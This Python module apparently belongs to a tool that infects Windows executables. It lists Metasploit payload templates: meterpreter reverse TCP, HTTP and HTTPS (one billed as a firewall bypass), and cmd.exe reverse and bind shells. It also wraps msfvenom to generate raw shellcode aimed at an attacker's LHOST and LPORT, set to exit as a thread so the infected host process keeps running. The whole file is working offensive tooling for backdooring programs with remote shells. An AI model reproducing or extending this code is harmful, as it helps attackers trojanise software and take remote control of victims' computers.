"""Built-in payload templates and msfvenom integration."""

from __future__ import annotations

import subprocess

from .log import log
from .models import PayloadTemplate, PEInfectorError

#: Built-in payloads offered in the interactive menu / via ``-p``.
PAYLOADS: dict[str, PayloadTemplate] = {
    "1": PayloadTemplate(
        name="Meterpreter Reverse TCP",
        payload_x86="windows/meterpreter/reverse_tcp",
        payload_x64="windows/x64/meterpreter/reverse_tcp",
        description="Full-featured Meterpreter shell (staged)",
        requires=("LHOST", "LPORT"),
    ),
    "2": PayloadTemplate(
        name="Meterpreter Reverse HTTP",
        payload_x86="windows/meterpreter/reverse_http",
        payload_x64="windows/x64/meterpreter/reverse_http",
        description="Meterpreter over HTTP (firewall bypass)",
        requires=("LHOST", "LPORT"),
    ),
    "3": PayloadTemplate(
        name="Meterpreter Reverse HTTPS",
        payload_x86="windows/meterpreter/reverse_https",
        payload_x64="windows/x64/meterpreter/reverse_https",
        description="Meterpreter over HTTPS (encrypted)",
        requires=("LHOST", "LPORT"),
    ),
    "4": PayloadTemplate(
        name="Shell Reverse TCP",
        payload_x86="windows/shell_reverse_tcp",
        payload_x64="windows/x64/shell_reverse_tcp",
        description="Simple cmd.exe reverse shell",
        requires=("LHOST", "LPORT"),
    ),
    "5": PayloadTemplate(
        name="Shell Bind TCP",
        payload_x86="windows/shell_bind_tcp",
        payload_x64="windows/x64/shell_bind_tcp",
        description="Port-listening cmd.exe shell",
        requires=("LPORT",),
    ),
    "6": PayloadTemplate(
        name="Meterpreter Stageless Reverse TCP",
        payload_x86="windows/meterpreter_reverse_tcp",
        payload_x64="windows/x64/meterpreter_reverse_tcp",
        description="Single-stage Meterpreter (larger, more stable)",
        requires=("LHOST", "LPORT"),
    ),
    "7": PayloadTemplate(
        name="Execute Command (calc.exe)",
        payload_x86="windows/exec",
        payload_x64="windows/x64/exec",
        description="For testing - Opens calculator",
        extra_args="CMD=calc.exe",
    ),
}

MSFVENOM_TIMEOUT = 60


class PayloadGenerator:
    """Shellcode generation via the external ``msfvenom`` tool."""

    @staticmethod
    def check_msfvenom() -> tuple[bool, str | None]:
        """Return ``(found, version_line)`` for the installed msfvenom."""
        try:
            result = subprocess.run(
                ["msfvenom", "--version"],
                capture_output=True,
                text=True,
                timeout=10,
            )
        except (FileNotFoundError, OSError):
            return False, None
        if result.returncode == 0:
            version = result.stdout.strip().split("\n")[0]
            return True, version
        return False, None

    @staticmethod
    def generate(
        payload_name: str,
        *,
        lhost: str | None = None,
        lport: str | None = None,
        extra_args: str | None = None,
    ) -> bytes:
        """Generate raw shellcode with msfvenom.

        Raises:
            PEInfectorError: If msfvenom fails, times out or is not installed.
        """
        cmd = ["msfvenom", "-p", payload_name, "-f", "raw"]

        if lhost:
            cmd.append(f"LHOST={lhost}")
        if lport:
            cmd.append(f"LPORT={lport}")
        if extra_args:
            cmd.extend(extra_args.split())

        # Exit as a thread so the host process is not killed when the
        # shellcode finishes.
        cmd.append("EXITFUNC=thread")

        log("\n[*] Generating payload...")
        log(f"    Command: {' '.join(cmd)}")

        try:
            result = subprocess.run(cmd, capture_output=True, timeout=MSFVENOM_TIMEOUT)
        except subprocess.TimeoutExpired:
            raise PEInfectorError("msfvenom timeout!") from None
        except OSError as e:
            raise PEInfectorError(f"Error: {e}") from e

        if result.returncode != 0:
            raise PEInfectorError(f"msfvenom error: {result.stderr.decode()}")

        shellcode = result.stdout
        log(f"[+] Payload generated: {len(shellcode)} bytes")
        return shellcode
